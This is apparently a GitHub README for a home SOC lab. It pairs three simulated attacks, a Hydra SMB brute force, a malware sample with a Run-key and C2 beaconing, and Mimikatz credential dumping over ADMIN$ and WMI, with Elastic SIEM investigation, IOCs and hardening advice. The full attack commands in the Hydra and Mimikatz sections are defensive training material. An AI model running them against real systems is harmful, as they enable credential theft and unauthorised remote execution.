# SOC-home-lab
Hey there,

One of the best ways to learn defensive security is to see an attack from both sides: launching real attack techniques and then detecting and investigating them as a defender would.

In this post I walk through the lab setup, the attacks, what the logs revealed, and the detection rules and firewall controls that would stop this attack in a real environment.

**Lab Architecture**

**Kali Linux** (VM) Attacker machine 

**Windows 10** (VM)Victim machine 

**Windows Host** OS Hosts the virtual machines and the Elastic SIEM 

**Elastic SIEM** Log collection, detection, and investigation

All three systems sit on the same isolated virtual network, so no traffic touches the internet.

# First let's get the lab set-up:

you should set-up a windows 10 vm and kali machine if you don't know how just follow this steps:

for windows set-up : https://www.youtube.com/watch?v=g8E53pMrbNo

for kali set-up : https://www.youtube.com/watch?v=nUrFpNUbMpc

Lets prepare the windows machine: 

sysmon install and configuration:

download sysmon from the official website from here:
( https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon )
move the file to c: directory and unzip it.

sysmon needs to be configured to log the needed events to complete investigation, download this file : 
https://github.com/SwiftOnSecurity/sysmon-config/blob/master/sysmonconfig-export.xml
move the file to sysmon file.

now open cmd.exe and navigate to the sysmon file then type : 
**Sysmon64.exe -i sysmonconfig.xml**

verify it's working:

open cmd.exe __ write: notepad.exe
<img width="1000" height="524" alt="image" src="https://github.com/user-attachments/assets/0e5274d1-b880-4aec-90ff-9cdd12f60469" />

---

hit enter.
now from search open _event viewr_
navigate to Applications and Services Logs → _Microsoft → Windows → Sysmon → Operational_

you will find the log generated like this

<img width="1000" height="522" alt="image" src="https://github.com/user-attachments/assets/048297ff-6da1-4b91-9e9a-ffaa4d39fb2f" />

as you can see process creation log for notpad.exe existed.

you will need to download and install _suricata_, you can find it here:

https://suricata.io/download/
install the .msi file extension.

---

**Before running any attack simulations, I needed a solid logging and detection backbone. I chose Elastic Cloud over a self-hosted ELK stack on my own hardware for a few practical reasons:**


  No resource drain on my laptop. Running Elasticsearch, Kibana, and ingest pipelines locally alongside Kali and Windows VMs would compete for CPU and RAM with the very systems I'm trying to attack and monitor.
  Faster setup. Elastic Cloud gives you a ready-to-use deployment (Elasticsearch, Kibana, Fleet Server) in minutes instead of manually installing and tuning each component.
  Scalability and flexibility. I can resize the deployment, add integrations, and test detection rules without worrying about local storage or performance limits.
  Production-like environment. Most real SOCs use cloud or hybrid SIEM deployments, so this mirrors what I'd encounter professionally.

Note: Why Elastic Over Splunk for This Lab?

_I already have Splunk installed, but for this series I went with Elastic Cloud since it let me get a fully managed SIEM running in minutes without worrying about ingestion limits, so I could focus on the attacks and detections rather than the platform itself._

**Deploying Elastic Cloud**

Signed up for an Elastic Cloud free trial.

Created a new deployment using a template bundling [Security threat detection].

Selected a nearby region and launched the deployment.

Deployment went live within minutes, providing the Kibana URL and Elasticsearch endpoint needed for agent enrollment.


note: i prefer to choose [Security threat detection].

After login follow this steps for set-up:

choose your project
<img width="1000" height="181" alt="image" src="https://github.com/user-attachments/assets/e984c33a-f117-4d03-8b4d-60be5a726972" />


search for fleet

Fleet → Agent Policies and Click Create agent policy

Fill in these fields:

Name Agent policy 1

Description Windows 10 Security Monitoring Policy

Namespace default

Collect agent logs Enabled

Collect agent metrics Enabled

Good, now open the agent policy and lets add some integrations:

Click Add integration

Search system.
<img width="1000" height="438" alt="image" src="https://github.com/user-attachments/assets/fed40c85-0c59-401d-aa0e-b29c4d08ca55" />


Click Add.

Configure the settings under Where to add this integration, select your policy :Agent policy 1 .

do the same steps for [suricata, windows-security-logs]

Now to add your windows machine

click add agent

Choose the appropriate architecture:

Windows x86_64 for most Intel/AMD computers.

Windows ARM64 only for ARM-based computers.


Elastic will display the installation instructions.

copy this code and run it on powershell as admin
<img width="1000" height="586" alt="image" src="https://github.com/user-attachments/assets/e9b70ce8-d5d8-4bea-91d2-addc8c0d248b" />


now go to fleet agents and you will see your agent online like this 
<img width="1000" height="334" alt="image" src="https://github.com/user-attachments/assets/8b29fa50-20da-4c9b-b1d5-be2a11b6839d" />


now go to discovery where you can see the logs

---
**Case 1**

**SMB Brute-Force Attack**

Attack Execution:

I started by using my Kali Linux machine to perform a brute-force attack against the Windows target machine. I used Hydra, a tool designed to automate password-guessing attacks, providing it with a list of usernames, a password wordlist, and the target machine's IP address.

The attack was conducted against the SMB service over TCP port 445 (which is disabled by defualt you should enable it), with the objective of identifying valid Windows credentials.

open your kali maachine
open terminal and type :
_hydra -L users.txt -P passwords.txt smb://your_windows_ip_

<img width="751" height="273" alt="Screenshot 2026-12-06 172431" src="https://github.com/user-attachments/assets/e58503f9-c9dd-483c-a8e1-4fa8d4f8a2a8" />

note: users.txt and passwords.txt is a lists of usernames and passwords used to guess the right username and password, you can make your own or use an existed list (_/usr/share/wordlists/rockyou.txt_)

**Findings**
After completing the attack, I switched to Elastic Security to investigate the generated security events. By examining the authentication logs, I identified multiple failed login attempts originating from the Kali Linux machine's IP address.

<img width="1300" height="803" alt="Screenshot 2026-12-10 222217" src="https://github.com/user-attachments/assets/fbf46eee-f0a4-4596-b040-9d86d6f6e424" />


Then I identified a subsequent successful authentication event (Event ID 4624) from the same source IP.

<img width="1398" height="295" alt="Screenshot 2026-12-06 173313" src="https://github.com/user-attachments/assets/830b580e-f5b2-47c9-8ec5-36b6303cc370" />

By correlating the repeated login failures with the successful authentication, I concluded that the activity was consistent with a successful brute-force attack.

You should identify the targeted user

<img width="1053" height="262" alt="Screenshot 2026-12-10 223048" src="https://github.com/user-attachments/assets/1bf28fc0-1c18-45ea-891f-92b73b601fb2" />

Following the investigation, the recommended response is to isolate the affected machine, suspend the compromised account's authentication privileges, and enforce a password reset before restoring normal access. Rather than deleting the account, I decided to retain it as a honeypot account. Any subsequent authentication attempt targeting this account, whether successful or unsuccessful, will be treated as a potential indicator of unauthorized activity and monitored through Elastic SIEM. A dedicated detection rule will be configured to generate alerts whenever such activity occurs, providing an additional layer of proactive threat detection.

Security note: The honeypot account should remain disabled for authentication, unprivileged, and isolated from sensitive resources to prevent it from becoming an entry point into the environment.

<img width="992" height="723" alt="Screenshot 2026-12-06 174026" src="https://github.com/user-attachments/assets/322717dc-7011-4456-bd31-45e03db1b733" />

**Indicators of Compromise (IOCs)**

**MITRE ATT&CK**: _T1110.001 – Password Guessing_

**Attacker IP Address**	_192.168.234.142_

**Target IP Address**	_192.168.234.139_

**Target Port**	_445/TCP_

**Protocol**	_SMB_

**Attack Tool**	_Hydra_

**Compromised Account**	_labtest_


During the investigation, I noticed that the Windows machine was configured to use NTLMv1, an outdated authentication protocol that is considered cryptographically weak and vulnerable to several attacks. It is recommended to use NTLMv2 as a minimum requirement. Where possible, authentication should be migrated toward more modern mechanisms such as Kerberos, reducing reliance on legacy authentication protocols and strengthening the overall security posture of the environment.



**Lessons Learned & Security Recommendations**

To prevent similar attacks in the future, I recommend implementing firewall policies to restrict inbound SMB traffic (TCP/445) to authorized hosts only and block unauthorized connection attempts(through white-listing or black-listing). Additionally, enforce account lockout policies, strong password requirements, and multi-factor authentication (MFA) wherever supported. Configure SIEM detection rules to identify and alert on excessive authentication failures, such as 10 or more failed login attempts within one minute from the same source IP or for the same account, followed by monitoring for suspicious successful logins. Finally, disable SMB services on endpoints where file sharing is not required, enforce modern authentication protocols (NTLMv2/Kerberos), and enable continuous monitoring of authentication activities to improve threat detection and response.

I would prefer Consider temporary source-IP blocking or rate limiting when repeated authentication failures are detected, with safeguards for legitimate users behind shared IP addresses.

...

**case 2**
**Malware Execution, Persistence & C2 Beaconing**
_Malware Execution & Investigation_
I obtained a malware sample from a public GitHub repository, which I will link below for reference and it's also has some interesting cases, you can explore them (_https://github.com/GL1T0H/End-To-End-SOC-Home-Lab_ ).**(note: the sample used on this case you will find it on glitch repo "Case 1")** 

<img width="1591" height="470" alt="Screenshot 2026-12-11 115215" src="https://github.com/user-attachments/assets/1a58a2c3-90ba-41d8-9465-f8307cb23eb7" />


I executed the sample inside my isolated Windows virtual machine to observe its behavior. Initially, Elastic Defend EDR detected the malware and moved it into quarantine, preventing it from executing.

<img width="1712" height="907" alt="Screenshot 2026-12-06 202936" src="https://github.com/user-attachments/assets/1282be67-3954-45c7-83f9-a2b520b35c24" />

<img width="1807" height="968" alt="Screenshot 2026-12-11 120527" src="https://github.com/user-attachments/assets/778e7fad-557f-4197-bf90-93b674d5fbfa" />


I noticed as you can see in my case Elastic Defend EDR detected the malware and moved it into quarantine, preventing its execution. And Windows Defender also detected and quarantined the sample when I temporarily disabled Elastic Defend and ran it again. Since the objective of this lab was to investigate malware behavior rather than experiment with defence evasion techniques, I decided to temporarily disable both protection solutions within the isolated VM and execute the sample again to continue the investigation.

......

Let's investigate, I ran the malware and the following details summarize the initially identified suspicious process, including its process ID (PID), executable name and path, associated user account and SID, and network-related information collected during the investigation.

<img width="995" height="460" alt="Screenshot 2026-12-06 211610" src="https://github.com/user-attachments/assets/56752d02-70da-427a-92a7-a10e445fdc00" />

and here, The process investigation identified explorer.exe as the parent process of the suspicious executable (text.exe). This indicates that the malware was launched through the Windows graphical user session, suggesting a potential user-initiated execution scenario, such as an employee unknowingly opening a malicious file, rather than execution through remote access or command-line activity.

(i ran it by myself to simulate internal attack cases)

<img width="1796" height="966" alt="Screenshot 2026-12-11 131740" src="https://github.com/user-attachments/assets/5722f905-9758-4428-8a45-134278d8f7ba" />

After this and during the investigation, I identified that the suspicious process (text.exe) modified the Windows Registry by creating a new entry under HKCU\Software\Microsoft\Windows\CurrentVersion\Run.

<img width="1775" height="912" alt="Screenshot 2026-12-06 212644" src="https://github.com/user-attachments/assets/c64ca068-fdaa-404f-8247-e8d1a531c27d" />


The registry modification was attributed to text.exe, indicating an attempt to establish persistence and ensure the malware executes automatically when the user logs in. 

<img width="950" height="232" alt="Screenshot 2026-12-06 212737" src="https://github.com/user-attachments/assets/6f48764d-6f4b-43a7-8e65-bbe1b7cd1482" />

Further investigation revealed that text.exe was repeatedly communicating with an external IP address, initiating a new outbound connection approximately every 30 seconds. This recurring communication pattern raised suspicion of Command-and-Control (C2) beaconing, suggesting that the malware may have been maintaining periodic contact with its remote infrastructure.

<img width="1532" height="585" alt="Screenshot 2026-12-06 213220" src="https://github.com/user-attachments/assets/6d6a76c8-1545-4c27-a1ec-922d5753047c" />

here is the view from kali (heartbeat connection or beacning): 

<img width="1165" height="802" alt="Screenshot 2026-12-06 213740" src="https://github.com/user-attachments/assets/1bd4baf2-f3af-470e-9b7c-59eb52551ef9" />
(you can find the C2.py in glitch repo too)

**Lessons Learned & Security Recommendations**

To prevent similar infections, I recommend blocking the identified C2 IP address through outbound firewall policies, restrict unauthorized modifications to Windows startup registry keys, and use application control to prevent untrusted executables from running. Configure Elastic SIEM alerts for registry persistence, suspicious process execution, and periodic outbound connections; maintain EDR and Windows Firewall protection at all times.

Indicators of Compromise (IOCs)

**File name** _text.exe_

**Process**  	_Suspicious executable launched by explorer.exe_

**Registry**	_HKCU\Software\Microsoft\Windows\CurrentVersion\Run_

**Behavior**	_Unauthorized registry modification_

**Network**	 _192.168.234.142_

**Beaconing** _Recurring outbound connections every 30 seconds to C2_

**MITRE ATT&CK** 	_T1547.001 – Registry Run Keys_

Use this IOCs to block the identified C2 IP address through outbound firewall policies, Remove the malware executable (_text.exe_), delete the malicious registry entry under _HKCU\Software\Microsoft\Windows\CurrentVersion\Run_, and block the identified C2 IP address through the firewall. Never disable or turn off your EDR security solution or Firewall on production systems.

....

**Case 3**

**Credential Theft via SMB and WMI**

The attack was performed from Kali Linux against the Windows victim machine. I configured an SMB server to transfer _mimikatz.exe_ to the victim through its administrative _ADMIN$_ share. After successfully transferring the executable to _C:\Windows\Temp_, we will use Impacket's _wmiexec.py_ to execute _Mimikatz.exe_ remotely through Windows Management Instrumentation (WMI). then ran _mimikatz.exe_ to attempt to extract credentials from Windows logon memory.


Before executing Mimikatz remotely, I prepared Kali Linux with the necessary SMB utilities to facilitate communication and file transfer between the attacker and victim machines.

On your Kali Linux, update the package repositories and installe the SMB client and Impacket utilities:

:::

_**sudo apt update**_

_**sudo apt install smbclient impacket-scripts -y**_

:::

<img width="1707" height="796" alt="Screenshot 2026-12-11 153614" src="https://github.com/user-attachments/assets/b94e6652-56d2-4d6b-a80b-f48e12932ee3" />


Download mimikatz from here ( _https://github.com/ParrotSec/mimikatz_ ) 

Navigate t your kali directory and run:

:::

_**mkdir tools**_

_**mv /home/kali/Downloads/mimikatz-master.zip /home/kali/tools**___

_**unzip mimikatz-master.zip**_

:::

Next, I used smbclient to connect to the Windows victim's administrative ADMIN$ share using the target machine's credentials. I then transferred mimikatz.exe to the Windows temporary directory.

:::

_**smbclient //WINDOWS_IP/ADMIN$ -U 'PC-1%PASSWORD' -c 'lcd /usr/share/windows-resources/mimikatz; prompt off; mput x64'**_

:::

The file was successfully transferred to:

_C:\Windows\Temp\mimikatz.exe_

After transferring the executable, I used Impacket's wmiexec.py to execute Mimikatz remotely through Windows Management Instrumentation (WMI).

:::

_**impacket-wmiexec 'PC-01:PASSWORD@WINDOWS_IP' "cd C:\Windows\x64 && mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""**_

:::

The command remotely launches Mimikatz and executes the following commands:

_privilege::debug_ – Attempts to enable the privileges required for accessing protected process information.

_sekurlsa::logonpasswords_ – Attempts to extract credential material from Windows logon memory.

_exit_ – Closes Mimikatz after execution.

<img width="957" height="589" alt="Screenshot 2026-12-07 211307" src="https://github.com/user-attachments/assets/af07ce2e-6e2b-4e3b-8028-4823cec75b3c" />


As you can see down there mimikatz successfully run and sends me back the credentials 


<img width="827" height="568" alt="Screenshot 2026-12-07 211336" src="https://github.com/user-attachments/assets/eed90cd1-9c6d-44bd-b554-4df1f81f8695" />


After executing the attack, I moved to **Elastic Security**

First i found i file created event with a specific user SID path _C:\windows\x64\mimikatz.exe_ 

<img width="1467" height="87" alt="Screenshot 2026-12-07 213520" src="https://github.com/user-attachments/assets/8807c90d-8fc1-4f17-915a-a2086ee1df15" />


After that I identified a process creation event associated with mimikatz.exe at a specific timestamp(this is an important evidence remember it). The event provided information about the executable, its execution context, and its parent process.


<img width="1815" height="966" alt="Screenshot 2026-12-07 214214" src="https://github.com/user-attachments/assets/edb11e79-b714-402c-8b93-d7232adf3e9a" />

The process was running under the NT AUTHORITY\NETWORK SERVICE security context, a built-in Windows service account. This indicates that the execution was associated with a service-level security context rather than a standard interactive user session.

note:  _WmiPrvSE.exe is a legitimate Windows system executable responsible for hosting Windows Management Instrumentation providers and handling WMI operations.
Its involvement in this investigation is consistent with the use of Impacket's wmiexec.py, which leverages WMI to execute commands remotely on Windows systems. this simulates the use of **LolBins** on a real life case._

Also here on the _CommandLine_ you can see **__1796670697.1529455**, don't worry i didn't know what is this too but i send it to an AI agent to explain it ( I did this because this is a home lab, isolated, and don't have any critical data to leak please don't do this on a real environment)

anyway, here is what i got

<img width="1806" height="691" alt="Screenshot 2026-12-07 230520" src="https://github.com/user-attachments/assets/fa4c410b-41f9-46ad-841f-caf83279b1f7" />


<img width="1562" height="693" alt="Screenshot 2026-12-07 230741" src="https://github.com/user-attachments/assets/25610503-a7cd-436a-8362-b74d4e51d1a2" />

What a very useful findings

The attacker's Clock is almost the same as the windows machine if anyone has a clue of what this can mean tell me on LinkedIn here ,) : ( _https://www.linkedin.com/in/mahmoud-abdalhamed-298540222/_ )

Ok, this AI agent response reveals that the command points to smb usage so this mimikatz executed through the network using SMB.  

While correlating the process creation event, I identified a successful Windows authentication event originating from the Kali Linux machine's IP address at the same timestamp(we've talked about it previoucly).


<img width="1792" height="965" alt="Screenshot 2026-12-07 215605" src="https://github.com/user-attachments/assets/c02cbaeb-9ccd-410e-962e-b3ef237cae42" />


Logon Type 3 means network logon 

So after correlating the findings, i assume that the potential scenario is 

The attacker used SMB to transfer _mimikatz.exe_ to the Windows victim machine.

The attacker authenticated successfully from the Kali Linux IP address(192.168.234.142), generating a Logon Type 3 event.

The attacker used Impacket's _wmiexec.py_ to execute Mimikatz remotely, with _WmiPrvSE.exe_ identified as the parent process.

Elastic Security recorded the creation of mimikatz.exe under the NT AUTHORITY\NETWORK SERVICE security context at the identified timestamp.

**Lessons Learned & Recommendations**

To prevent similar attacks and reduce the risk of credential theft and unauthorized remote execution, I recommend you to Configure firewall policies to restrict SMB communication and prevent unauthorized access to administrative shares such as ADMIN$. Allow SMB traffic (TCP/445) only between explicitly authorized systems. Additionally, restrict WMI traffic to trusted management hosts and block unnecessary remote connections. you also need to Limit the use of privileged accounts and enforce the principle of **least privilege**.

Don't forget to enable Windows Defender Credential Guard and LSASS protection where supported to reduce the risk of credential extraction using tools such as Mimikatz. and keep EDR, antivirus, and Windows Firewall enabled with real-time protection.

And on elastic Create detection rules to identify suspicious WMI-based process execution, unauthorized SMB administrative-share access, unusual network logons, and processes attempting to access LSASS memory.

Additional recommendation: use **Network Segmentation** to isolate critical servers and administrative systems from ordinary workstations. 

These recommended controls address the attack's transfer, execution, and credential-theft stages rather than relying on a single blocked port.

**IOCs**

| Malicious executable | `mimikatz.exe` |
| SHA-256 | `7accd179e8a6b2fc907e8d087c52a7f48084852724b03d25bebcada1acbca5` |
| Execution tool | Impacket `wmiexec.py` |
| Parent process | `C:\Windows\System32\wbem\WmiPrvSE.exe` |
| SMB administrative share | `ADMIN$` |
| Execution account | `NT AUTHORITY\NETWORK SERVICE` |
| Attacker IP | `[192.168.234.142]` |
| Target IP | `[192.168.234.139]` |
| Network activity | SMB-based file transfer and remote WMI execution |

**Note:** `WmiPrvSE.exe` is a legitimate Windows process. Its presence is contextual evidence of WMI activity, not an IOC by itself. No file hash or specific C2 indicator was provided.

**MITRE ATT&CK tactics** 
Execution   _Windows Management Instrumentation (WMI)_  **T1047** 
Credential Access  _OS Credential Dumping_  **T1003** 
Credential Access  _LSASS Memory_  **T1003.001** 
Lateral Movement  _SMB/Windows Admin Shares_  **T1021.002** 

---

**This repository is an ongoing project, not a final destination. I intend to maintain and expand it periodically by adding new attack scenarios, investigation cases, detection techniques, and practical SOC exercises as I continue developing my skills and gaining experience.**

**I am pleased to share this work with the cybersecurity community, and I sincerely hope it provides value and helps others build, practice, and improve their own SOC labs.**

**If you have any questions, need assistance, or would like to exchange ideas, please feel free to reach out to me through LinkedIn. I would be happy to connect and help whenever possible.**

**LinkedIn: [ _https://www.linkedin.com/in/mahmoud-abdalhamed-298540222/_ ]**

**Thank you for taking the time to explore my repository.**
